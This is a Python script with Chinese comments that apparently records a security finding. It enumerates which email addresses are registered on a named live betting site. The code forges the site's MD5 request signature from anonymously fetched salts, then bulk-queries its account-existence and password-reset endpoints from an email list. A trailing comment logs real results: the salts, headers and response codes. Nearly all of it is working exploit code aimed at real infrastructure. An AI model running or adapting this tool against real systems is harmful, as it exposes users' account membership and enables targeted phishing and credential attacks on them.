#!/usr/bin/env python3
"""
EaglePOP / vpbet1 站群 /api/web 匿名邮箱账号存在性枚举
接口: /api/web/accountExist, /api/web/resetPasswordBefore, /api/web/sendEmailCode

share = md5( md5(shareChatMessage) + s + md5(shareChatRoomMessage) )
  s = 请求 body 的 sort_keys 紧凑 JSON（json.dumps(..., sort_keys=True, separators=(",",":"))）

用法:
  python3 vpbet_account_exist_enum.py check a@x.tld b@y.tld
  python3 vpbet_account_exist_enum.py list emails.txt
环境变量:
  BASE=https://vpbet1.us   目标站点
  SLEEP=0.8                每条间隔（秒）
"""

import hashlib
import json
import os
import sys
import time
import urllib.error
import urllib.request

BASE = os.environ.get("BASE", "https://vpbet1.us").rstrip("/")
SLEEP = float(os.environ.get("SLEEP", "0.8"))
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")


def md5(s: str) -> str:
    return hashlib.md5(s.encode()).hexdigest()


def _body(obj):
    if obj is None:
        return ""
    return json.dumps(obj, sort_keys=True, separators=(",", ":"))


def _post(path, obj, share=None, timeout=25):
    body = _body(obj)
    headers = {
        "Content-Type": "application/json",
        "User-Agent": UA,
        "tid": "10",
        "channel": "1000",
        "areaCode": "US",
        "flinkServerRegion": "US",
        "language": "en",
    }
    if share:
        headers["share"] = share
    req = urllib.request.Request(BASE + "/api" + path,
                                 data=body.encode(),
                                 headers=headers,
                                 method="POST")
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def get_salts():
    """匿名取签名盐；hall/platform 本身不需要 share。"""
    st, txt = _post("/web/hall/platform", {"domain": BASE})
    data = json.loads(txt)["data"]
    return data["shareChatMessage"], data["shareChatRoomMessage"]


CHAT, ROOM = get_salts()


def call(path, obj):
    s = _body(obj)
    share = md5(md5(CHAT) + s + md5(ROOM))
    st, txt = _post(path, obj, share=share)
    try:
        j = json.loads(txt)
    except Exception:
        j = {"raw": txt[:200]}
    return st, j


def check(email):
    """exists / free / unknown，并用 resetPasswordBefore 做交叉验证。"""
    st1, a = call("/web/accountExist", {"email": email})
    st2, r = call("/web/resetPasswordBefore", {"account": email})

    if a.get("code") == 10010502 or r.get("code") == 0:
        verdict = "exists"
    elif a.get("code") == 0 and r.get("code") == 10010503:
        verdict = "free"
    else:
        verdict = "unknown"          # 10301000=签名错 / 其它业务码

    print(json.dumps({
        "email": email,
        "verdict": verdict,
        "accountExist": {"http": st1, "code": a.get("code"), "message": a.get("message")},
        "resetPasswordBefore": {"http": st2, "code": r.get("code"), "message": r.get("message")},
    }, ensure_ascii=False))
    return verdict


def main():
    if len(sys.argv) < 3:
        print(__doc__)
        sys.exit(1)
    mode, arg = sys.argv[1], sys.argv[2]
    if mode == "check":
        emails = sys.argv[2:]
    elif mode == "list":
        with open(arg, encoding="utf-8") as f:
            emails = [ln.strip() for ln in f if ln.strip() and not ln.startswith("#")]
    else:
        print("mode must be check|list")
        sys.exit(1)

    for i, e in enumerate(emails):
        check(e)
        if i != len(emails) - 1:
            time.sleep(SLEEP)


if __name__ == "__main__":
    main()

# ---------------------------------------------------------------------------
# 2026-11-11 实测记录（task#84 / finding_id=768，https://vpbet1.us）
# 盐: shareChatMessage=jackpot  shareChatRoomMessage=bonus
# 请求头: share + tid:10 + channel:1000 + areaCode:US + flinkServerRegion:US + language:en
#   POST /api/web/accountExist {"email":"probe1794397095@protonmail.com"}
#     -> 200 {"code":10010502,"message":"Email is already taken"}
#   POST /api/web/accountExist {"email":"nobody_zz9988@example.com"}
#     -> 200 {"code":0,"message":"success"}
#   POST /api/web/resetPasswordBefore {"account":"probe1794397095@protonmail.com"}
#     -> 200 {"code":0,"message":"success"}
#   POST /api/web/resetPasswordBefore {"account":"nobody_zz9988@example.com"}
#     -> 200 {"code":10010503,"message":"Account does not exist, please register"}
#   POST /api/web/sendEmailCode {"account":"<未注册>","template":"confirmPasswordReset"}
#     -> 200 {"code":10010503,"message":"Account does not exist"}
# 注意：sendEmailCode 对已注册邮箱会真发信（有副作用），仅对自有邮箱验证。
# 签名层细节见同平台条目 eaglepop-vpbet-share-signature-offline-forgery-md5。
# ---------------------------------------------------------------------------
